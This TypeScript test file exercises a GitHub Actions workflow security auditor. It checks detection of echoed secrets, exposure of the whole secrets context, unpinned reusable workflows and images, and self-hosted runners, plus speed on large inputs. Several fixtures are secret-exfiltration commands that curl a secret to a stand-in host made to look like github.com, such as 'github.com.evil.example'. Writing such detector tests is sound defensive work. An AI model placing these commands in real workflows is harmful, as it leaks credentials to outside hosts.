/**
 * Detection gaps in `workflow-security-audit`: each workflow below used to
 * report risk low with no findings.
 *
 * Fail-before receipt:
 * archive/receipts/2026-12-23-test-run-wsa-detection-gaps-fail-before.json.
 */

import { describe, expect, it } from "vitest";
import "./workflow-security-audit.js";
import { getExecutor } from "./index.js";

type Finding = { severity: string; category: string; location: string; description: string };
type Output = { risk_level: string; findings: Finding[] };

const run = async (workflow: string) =>
  ((await getExecutor("workflow-security-audit")!({ workflow })) as { output: Output }).output;

/** A workflow with nothing else to report, so every finding comes from `job`. */
const wf = (...job: string[]) => ["on: [push]", "permissions: {}", "jobs:", "  j:", ...job].join("\n");
const steps = (...lines: string[]) => wf("    runs-on: ubuntu-latest", "    steps:", ...lines);
const SHA = "0123456789abcdef0123456789abcdef01234567";

/** `[severity, category, location]` of every finding. */
const found = async (workflow: string) =>
  (await run(workflow)).findings.map((f) => [f.severity, f.category, f.location]);

const ECHOED = [["critical", "secret_exposure", "jobs.j.steps[0]"]];

describe("echoed secrets", () => {
  const cases: Array<[string, string]> = [
    ["a name with digits", "${{ secrets.AWS_S3_KEY }}"],
    ["a lower-case name", "${{ secrets.token }}"],
    ["a name with a hyphen", "${{ secrets.my-token }}"],
    ["the context in capitals", "${{ SECRETS.TOKEN }}"],
    ["single-quoted index", "${{ secrets['TOKEN'] }}"],
    ["double-quoted index", '${{ secrets["TOKEN"] }}'],
    ["computed index", "${{ secrets[matrix.name] }}"],
    ["no spaces", "${{secrets.TOKEN}}"],
    ["inside a function", "${{ format('{{0}}', secrets.TOKEN) }}"],
    ["after an operator", "${{ inputs.a || secrets.TOKEN }}"],
  ];
  for (const [what, ref] of cases) {
    it(what, async () => {
      const out = await run(steps(`      - run: |`, `          echo ${ref}`));
      expect(out.findings.map((f) => [f.severity, f.category, f.location])).toEqual(ECHOED);
      expect(out.findings[0]!.description).toContain(`echo secret ${ref} `);
    });
  }

  it("the whole context, echoed", async () => {
    expect(await found(steps("      - run: echo '${{ toJSON(secrets) }}'"))).toEqual([
      ["critical", "secret_exposure", "jobs.j.steps[0]"],
      ["high", "secret_exposure", "jobs.j.steps[0]"],
    ]);
  });

  it("sends one to an outside host that only starts like github.com", async () => {
    expect(await found(steps("      - run: curl -d ${{ secrets.TOKEN }} https://github.com.evil.example/x"))).toEqual([
      ["high", "secret_exposure", "jobs.j.steps[0]"],
    ]);
  });

  it("an indexed secret mapped to a lower-case env var", async () => {
    expect(await found(steps("      - run: make", "        env:", "          token: ${{ secrets['TOKEN'] }}"))).toEqual([
      ["low", "secret_exposure", "jobs.j.steps[0]"],
    ]);
  });

  it("not text that only mentions secrets", async () => {
    const quiet = [
      "echo secrets.TOKEN",
      "echo ${{ 'secrets.TOKEN' }}",
      "echo ${{ needs.a.outputs.secrets }}",
      "echo ${{ env.my-secrets }}",
    ];
    for (const run of quiet) expect(await found(steps(`      - run: ${run}`))).toEqual([]);
  });
});

describe("the whole secrets context", () => {
  const ALL = "${{ toJSON(secrets) }}";
  const cases: Array<[string, string, string]> = [
    ["a step env", steps("      - run: make", "        env:", `          ALL: ${ALL}`), "jobs.j.steps[0]"],
    ["a step input", steps(`      - uses: actions/github-script@${SHA}`, "        with:", `          a: ${ALL}`), "jobs.j.steps[0]"],
    ["secrets.*", steps("      - run: make ${{ join(secrets.*, ',') }}"), "jobs.j.steps[0]"],
    ["a job env", wf("    runs-on: ubuntu-latest", "    env:", `      ALL: ${ALL}`), "jobs.j.env"],
    ["the workflow env", `env:\n  ALL: ${ALL}\n${steps("      - run: make")}`, "env"],
    ["a reusable workflow input", wf("    uses: ./.github/workflows/x.yml", "    with:", `      a: ${ALL}`), "jobs.j.with"],
  ];
  for (const [what, workflow, location] of cases) {
    it(what, async () => {
      expect(await found(workflow)).toEqual([["high", "secret_exposure", location]]);
    });
  }
});

describe("reusable workflows", () => {
  const uses = (ref: string, ...more: string[]) => wf(`    uses: ${ref}`, ...more);
  const PATH = "evil/repo/.github/workflows/a.yml";
  const pins = async (workflow: string) =>
    (await found(workflow)).filter(([, category]) => category === "action_pinning");

  it("a branch ref, with and without inherited secrets", async () => {
    for (const workflow of [uses(`${PATH}@main`), uses(`${PATH}@main`, "    secrets: inherit")]) {
      expect(await pins(workflow)).toEqual([["critical", "action_pinning", "jobs.j.uses"]]);
      expect((await run(workflow)).risk_level).toBe("critical");
    }
  });

  it("a version tag is high, and critical when secrets are inherited", async () => {
    expect(await pins(uses(`${PATH}@v1`))).toEqual([["high", "action_pinning", "jobs.j.uses"]]);
    expect(await pins(uses(`${PATH}@v1`, "    secrets: inherit"))).toEqual([
      ["critical", "action_pinning", "jobs.j.uses"],
    ]);
  });

  it("a pinned third-party workflow is reported as third-party only", async () => {
    expect(await found(uses(`${PATH}@${SHA}`))).toEqual([["info", "trusted_publishers", "jobs.j.uses"]]);
  });

  it("a local workflow is not unpinned", async () => {
    expect(await found(uses("./.github/workflows/x.yml", "    secrets: inherit"))).toEqual([]);
  });
});

describe("container actions", () => {
  const image = (ref: string) => found(steps(`      - uses: docker://${ref}`));

  it("no tag or latest is critical, another tag is high", async () => {
    for (const ref of ["alpine", "alpine:latest", "host:5000/img"]) {
      expect(await image(ref)).toEqual([["critical", "action_pinning", "jobs.j.steps[0]"]]);
    }
    expect(await image("host:5000/img:3")).toEqual([["high", "action_pinning", "jobs.j.steps[0]"]]);
  });

  it("an image pinned by digest is not reported", async () => {
    expect(await image(`alpine@sha256:${"a".repeat(64)}`)).toEqual([]);
  });
});

describe("self-hosted runners", () => {
  const cases: Array<[string, string]> = [
    ["not the first label", "[linux, self-hosted]"],
    ["other capitals", "Self-Hosted"],
    ["object form, one label", "{ group: g, labels: self-hosted }"],
    ["object form, a list", "{ labels: [linux, self-hosted] }"],
  ];
  for (const [what, runsOn] of cases) {
    it(what, async () => {
      expect(await found(wf(`    runs-on: ${runsOn}`))).toEqual([["medium", "runner_security", "jobs.j"]]);
    });
  }

  it("not a hosted label or a group alone", async () => {
    for (const runsOn of ["[ubuntu-latest]", "{ group: larger }"]) {
      expect(await found(wf(`    runs-on: ${runsOn}`))).toEqual([]);
    }
  });
});

describe("the new scans stay linear", () => {
  const big = (chunk: string) => chunk.repeat(Math.floor(50_000 / chunk.length));
  /** One long string, reached by alias from 300 steps. */
  const shared = (body: string) =>
    [
      "on: [push]",
      "permissions: {}",
      `s: &s '${body.replaceAll("'", "''")}'`,
      "jobs:",
      "  j:",
      "    runs-on: ubuntu-latest",
      "    steps:",
      ...Array.from({ length: 300 }, () => "      - env: { a: *s }\n        with: { b: *s }"),
    ].join("\n");
  const shapes: Array<[string, string]> = [
    ["unclosed expressions", big("${{ x ")],
    ["unclosed indexes", big('${{ secrets["')],
    ["many references", big("${{ secrets.A }}")],
    ["one long expression", `\${{ ${big("secrets.A ")}}}`],
  ];
  for (const [what, body] of shapes) {
    it(what, async () => {
      const workflow = shared(body);
      const started = process.cpuUsage();
      await run(workflow);
      const { user, system } = process.cpuUsage(started);
      expect((user + system) / 1000).toBeLessThan(1000);
    });
  }
});

describe("a secret that is only tested or compared is not echoed", () => {
  const echo = (line: string) => found(steps("      - run: |", `          ${line}`));
  const quiet = [
    `echo "has_key=\${{ secrets.KEY != '' }}" >> "$GITHUB_OUTPUT"`,
    `echo "mode=\${{ secrets.KEY && 'full' || 'dry' }}"`,
    `echo \${{ secrets.KEY == '' }}`,
    `echo \${{ '' != secrets.KEY }}`,
    "echo ${{ !secrets.KEY }}",
    "echo ${{ secrets['KEY'] < 1 }}",
    "echo ${{ 1 >= secrets.KEY }}",
    `if [ "\${{ secrets.KEY == '' }}" = true ]; then curl https://example.com; fi`,
  ];
  for (const line of quiet) {
    it(`quiet: ${line}`, async () => {
      expect(await echo(line)).toEqual([]);
    });
  }

  const loud = [
    "echo ${{ secrets.KEY }}",
    "echo ${{ secrets.KEY || 'd' }}",
    "echo ${{ inputs.key || secrets.KEY }}",
    "echo ${{ inputs.a == 'b' && secrets.KEY }}",
    "echo ${{ secrets.OTHER && secrets.KEY }}",
    "echo ${{ secrets.KEY != '' && secrets.KEY || 'none' }}",
    "echo ${{ format('{0}', secrets.KEY) }}",
  ];
  for (const line of loud) {
    it(`loud: ${line}`, async () => {
      expect(await echo(line)).toEqual(ECHOED);
    });
  }
});

describe("curl hosts that are not github.com", () => {
  const send = (url: string) => found(steps(`      - run: curl -d \${{ secrets.T }} ${url}`));

  it("github.com as userinfo or a prefix is reported", async () => {
    for (const url of ["https://github.com:x@evil.example/", "https://github.com:443@evil.example/"]) {
      expect(await send(url)).toEqual([["high", "secret_exposure", "jobs.j.steps[0]"]]);
    }
  });

  it("github.com itself, with or without a port or path, is not", async () => {
    for (const url of ["https://github.com", "https://github.com/a", "https://api.github.com:443/x", '"https://github.com"']) {
      expect(await send(url)).toEqual([]);
    }
  });
});

describe("one long value on every job or step through an alias", () => {
  const many = (n: number, line: (i: number) => string) => Array.from({ length: n }, (_, i) => line(i));
  const jobs = (anchor: string, n: number, body: string) =>
    ["on: [push]", "permissions: {}", `x: &v ${anchor}`, "jobs:", ...many(n, (i) => `  j${i}: ${body}`)].join("\n");
  const inSteps = (anchor: string, body: string) =>
    ["on: [push]", "permissions: {}", `x: &v ${anchor}`, "jobs:", "  j:", "    steps:", ...many(900, () => `      - ${body}`)].join("\n");
  const long = "A".repeat(20_000);
  const labels = `[${many(15_000, () => "a").join(",")}]`;
  const elevens = `[${many(2_500, () => "abcdefghijk").join(",")}]`;

  const shapes: Array<[string, string]> = [
    ["a long runner label", jobs(long, 2000, "{runs-on: *v}")],
    ["a long runner list", jobs(labels, 1200, "{runs-on: *v}")],
    ["a list of labels of the matching length", jobs(elevens, 1200, "{runs-on: *v}")],
    ["a long list in the labels form", jobs(labels, 900, "{runs-on: {labels: *v}}")],
    ["a long job uses", jobs(long, 2000, "{uses: *v}")],
    ["a long docker uses", inSteps(`docker://${long}`, "uses: *v")],
    ["a long job env string", jobs(long, 900, "{env: *v, with: *v, secrets: *v}")],
    ["a long step run, env and input", inSteps(long, "{run: *v, env: {a: *v}, with: {b: *v}}")],
  ];

  /** Best of three of the smaller of wall and CPU time, so a busy machine does not fail it. */
  const fastest = async (workflow: string) => {
    let best = Infinity;
    for (let i = 0; i < 3; i++) {
      const wall = performance.now();
      const cpu = process.cpuUsage();
      await run(workflow);
      const { user, system } = process.cpuUsage(cpu);
      best = Math.min(best, performance.now() - wall, (user + system) / 1000);
    }
    return best;
  };

  for (const [what, workflow] of shapes) {
    it(what, async () => {
      expect(await fastest(workflow)).toBeLessThan(400);
    });
  }
});
